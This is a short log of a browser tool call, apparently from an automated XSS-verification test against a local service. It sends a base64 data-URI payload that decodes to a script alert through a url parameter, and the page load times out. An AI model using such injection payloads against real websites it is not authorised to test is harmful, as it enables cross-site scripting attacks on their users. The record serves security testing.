# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-6
- **Identifier**: browser_data_uri_iframe_exec
- **Call ID**: 3KlDYjEpyrxtVrpAmAfb7fEQFhk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: xss-verify
timeout: 10
url: http://127.0.0.1:32832/page?url=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=xss-verify, headless=true
[error] failed to navigate to http://127.0.0.1:32832/page?url=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
